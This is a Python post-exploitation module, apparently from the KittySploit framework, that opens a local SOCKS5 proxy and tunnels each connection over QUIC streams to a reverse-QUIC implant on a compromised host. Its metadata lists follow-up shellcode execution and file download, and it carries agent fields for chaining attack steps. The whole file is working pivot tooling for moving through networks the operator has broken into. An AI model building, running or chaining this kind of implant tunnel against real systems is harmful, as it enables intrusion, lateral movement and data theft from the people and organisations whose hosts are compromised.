#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""SOCKS5 pivot on the operator host, relayed through QUIC streams to the implant."""

from __future__ import annotations

import time

from kittysploit import *
from lib.protocols.quic.quic_session_mixin import QuicSessionMixin
from lib.protocols.quic.socks_bridge import QuicSocksBridge


class Module(Post, QuicSessionMixin):
    __info__ = {
        "name": "QUIC SOCKS Over Stream",
        "description": (
            "Bind a local SOCKS5 proxy and bridge each connection over QUIC auxiliary streams "
            "(requires implant from payloads/singles/cmd/multi/python_reverse_quic with ~socks~ support)."
        ),
        "author": "KittySploit Team",
        "session_type": SessionType.QUIC,
        "tags": ["quic", "pivot", "socks", "tunnel", "post"],
        "references": ["https://datatracker.ietf.org/doc/html/rfc1928"],
        "agent": {
            "risk": "critical",
            "approval_required": True,
            "effects": ["network_pivot"],
            "chain": {
                "consumes_capabilities": ["quic"],
                "suggested_followups": [
                    "post/quic/file/download_file",
                    "post/quic/manage/exec_shellcode",
                ],
            },
        },
    }

    bind_host = OptString("127.0.0.1", "Local SOCKS bind address", False)
    bind_port = OptPort(11080, "Local SOCKS port", False)
    duration = OptInteger(
        120,
        "Seconds to keep the SOCKS listener active (0 = until interrupt)",
        False,
    )
    dry_run = OptBool(False, "Print plan only", False)

    def check(self):
        return self._session_is_quic()

    def run(self):
        if not self.check():
            return False

        host = str(self.bind_host or "127.0.0.1").strip()
        port = int(self.bind_port or 11080)
        duration = int(self.duration or 120)

        print_info("=" * 80)
        print_status("QUIC SOCKS pivot")
        print_info(f"  Local SOCKS: socks5://{host}:{port}")
        print_info("  Each CONNECT opens a TCP socket on the implant and relays on a QUIC stream")
        print_warning("Regenerate/redeploy the Python QUIC payload if ~socks~ commands are unsupported")

        if self.dry_run:
            print_warning("dry_run — not starting listener")
            return True

        client = self.open_quic()
        bridge = QuicSocksBridge(client, bind_host=host, bind_port=port)
        if not bridge.start():
            print_error(f"Could not bind SOCKS on {host}:{port}")
            return False

        print_success(f"SOCKS5 listening on {bridge.listen_addr}")
        print_info("Configure tools: export proxychains=socks5://127.0.0.1:{port} or browser proxy")

        try:
            if duration <= 0:
                while True:
                    time.sleep(1.0)
            else:
                end = time.time() + duration
                while time.time() < end:
                    time.sleep(0.5)
        except KeyboardInterrupt:
            print_status("Stopping QUIC SOCKS pivot...")

        bridge.stop()
        print_success("QUIC SOCKS pivot stopped")
        return True